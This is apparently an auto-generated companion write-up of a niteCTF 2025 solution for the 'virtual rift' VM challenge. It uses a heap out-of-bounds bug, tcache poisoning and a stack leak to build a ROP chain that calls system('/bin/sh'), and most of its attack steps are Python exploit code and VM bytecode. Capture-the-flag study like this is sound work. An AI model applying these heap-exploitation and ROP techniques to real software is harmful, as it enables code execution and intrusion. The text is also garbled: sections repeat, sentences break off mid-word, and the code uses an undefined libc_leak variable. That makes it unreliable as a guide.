# virtual rift Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5B37F81C2D225E91`
> Repository: Cryptonite-MIT/niteCTF-2025
> Original path: binex/virtual_rift/solution/README.md
> Source: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/binex/virtual_rift/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** NiteCTF 2025
**Difficulty:** 

## Description

The VM's RAM is allocated with a size of 0x4000 bytes (16KB): However, all bounds check assumes VM's RAM size is 0xFFFF (65KB): This allows a program running inside the VM to read from and write to memory far beyond the allocated 0x4000 bytes, leading to a heap out-of-bounds condition.

## Concept

The VM's RAM is allocated with a size of 0x4000 bytes (16KB): However, all bounds check assumes VM's RAM size is 0xFFFF (65KB): This allows a program running inside the VM to read from and write to memory far beyond the allocated 0x4000 bytes, leading to a heap out-of-bounds condition.

## Objective

Reproduce the documented solution for virtual rift Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Heap Grooming
- 2. Information Leak
- 2. Information Leak (command 2)
- 3. Arbitrary Write and Stack Leak

## Tools

python

## Phases

### analysis: 1. Heap Grooming

The first step is to manipulate the heap to create a predictable layout. This is done by creating a user and then creating three programs of specific sizes. The 0x68 size is chosen to match the size of the User struct.

```python
create_user(r, 0, b"arikazo0")

select_user(r, 0)
create_program(r, 0, 0x430, b"random_stuff")
create_program(r, 1, 0x68, b"random_stuff")
create_program(r, 2, 0x68, b"random_stuff")
```

### analysis: 2. Information Leak

Next, we leak heap and libc addresses. This is done by creating a program that reads from memory outside the VM's RAM and prints the contents. This program reads 8 bytes from offset 13680 (0x3570) and 8 bytes from offset 12560 (0x3110) relative to the start of the VM's data segment (0x1000). These offsets are carefully chosen to point to locations in heap that contains (the heap and libc) that are outside the VM's 0x4000 byte RAM. deleted program 1 is at ram_memory + 0x1000 + 13680. It contains

Documented artifact:
push constant 13680
push constant 8
print xb
push constant 12560
push constant 8
print xb
exit

### analysis: 2. Information Leak (command 2)

Next, we leak heap and libc addresses. This is done by creating a program that reads from memory outside the VM's RAM and prints the contents. This program reads 8 bytes from offset 13680 (0x3570) and 8 bytes from offset 12560 (0x3110) relative to the start of the VM's data segment (0x1000). These offsets are carefully chosen to point to locations in heap that contains (the heap and libc) that are outside the VM's 0x4000 byte RAM. deleted program 1 is at ram_memory + 0x1000 + 13680. It contains

```python
# The offset is from ram_address + 0x1000
create_program(r, 3, 0x68, b"\x00\x70\x35\x00\x08\x00\x19\x01\x00\x10\x31\x00\x08\x00\x19\x01\x1c")

delete_program(r, 1)
delete_program(r, 2)
delete_program(r, 0)
execute_program(r, 3)

r.recvuntil(b"Loaded")
r.recvline()
hexline = r.recvline().strip()

data = bytes.fromhex(hexline.decode())
heap_raw  = data[:8]
libc_raw  = data[8:]

heap_leak = u64(heap_raw) << 12
libc.address = libc_leak - 0x1e8b20
```

### analysis: 3. Arbitrary Write and Stack Leak

Now that we have the necessary addresses, we can poison tcache so that malloc will return arbitray address. We will overwrite the fd pointer of a freed tcache chunk to point to environ - 0x68. environ is a variable in libc that points to the environment variables on the stack. This program reads 8 bytes from the user and writes them to offset 13824 (0x3600). This is the address of deleted program 2 When we create user 2, malloc will return a pointer to environ - 0x68. The stack address is locate

Documented artifact:
push constant 13824
push constant 8
read
exit

**Expected:** return arbitray address.

### analysis: 3. Arbitrary Write and Stack Leak (command 2)

Now that we have the necessary addresses, we can poison tcache so that malloc will return arbitray address. We will overwrite the fd pointer of a freed tcache chunk to point to environ - 0x68. environ is a variable in libc that points to the environment variables on the stack. This program reads 8 bytes from the user and writes them to offset 13824 (0x3600). This is the address of deleted program 2 When we create user 2, malloc will return a pointer to environ - 0x68. The stack address is locate

```python
mask = heap_leak >> 12

# writes environ to deleted program 2
create_program(r, 4, 0x100, b"\x00\x00\x36\x00\x08\x00\x1a\x1c")
execute_program(r, 4)
r.sendline(p64(mask ^ (libc.symbols['environ'] - (0x68) )))

back_to_main_menu(r)

# deleted program address is returned here
# user struct size is 0x68
create_user(r, 1, "arikazo1")

# &(environ - 0x68) is the address of this user struct. Last 20 bytes is username. After 20 bytes comes stack address
# which is printed along with username
create_user(r, 2, "a"*20)

stack_leak = u64(r.recvuntil(b"created\n").strip()[25:-8].ljust(8, b"\x00"))
```

**Expected:** return arbitray address.

### analysis: 4. Return Address Overwrite

The final step is to overwrite the saved return address of the handle_active_user function on the stack. This program writes 8 bytes to offset 13104 (0x3330). This is the address of deleted program 6. This overwrites the fd pointer of a freed tcache chunk with the address of the saved return address on the stack.

Documented artifact:
push constant 13104
push constant 8
read

**Expected:** return address of the handle_active_user function on the stack.

### analysis: 4. Return Address Overwrite (command 2)

The final step is to overwrite the saved return address of the handle_active_user function on the stack. This program writes 8 bytes to offset 13104 (0x3330). This is the address of deleted program 6. This overwrites the fd pointer of a freed tcache chunk with the address of the saved return address on the stack.

```python
select_user(r, 0)
create_program(r, 5, 0x100, b"random_stuff")
create_program(r, 6, 0x100, b"random_stuff")

#push constant 13104
#push constant 8
#read
create_program(r, 7, 0x100, b"\x00\x30\x33\x00\x08\x00\x1a")
delete_program(r, 5)
delete_program(r, 6)

# address of ret_addr of function that handles active user
ret_addr = stack_leak - (0x1a0 + 0x8)
# writes ret_addr - 0x8 to deleted program 6.
# -0x8 because tcache was not alligned
# canary is not present in this function.
execute_program(r, 7)
r.sendline(p64(mask ^ (ret_addr)))
```

**Expected:** return address of the handle_active_user function on the stack.

### exploitation: 5. ROP Chain and Shell

Now, when we allocate a new program, it will be allocated at the location of the overwritten return address. We can then write a ROP chain to this program. When the function that handles active user returns, it will execute our ROP chain, which calls system("/bin/sh") and gives us a shell. Solve script

```python
# challenge/solve.py
rop = ROP(libc)
bin_sh = next(libc.search("/bin/sh"))
pop_rdi = rop.find_gadget(["pop rdi", "ret"])
ret = rop.find_gadget(["ret"])

rop.raw(pop_rdi)
rop.raw(bin_sh)
rop.raw(ret)
rop.raw(p64(libc.symbols["system"]))

create_program(r, 8, 0x100, b"random_stuff")
create_program(r, 9, 0x100, b"A"*8 + flat(rop.chain()))
back_to_main_menu(r)
```

**Expected:** return address.

## Source

- Repository: `Cryptonite-MIT/niteCTF-2025`
- Path: `binex/virtual_rift/solution/README.md`
- Commit: `4843a9002bdabb7897a5a3d6ec8e225999dabf55`
- URL: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/binex/virtual_rift/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
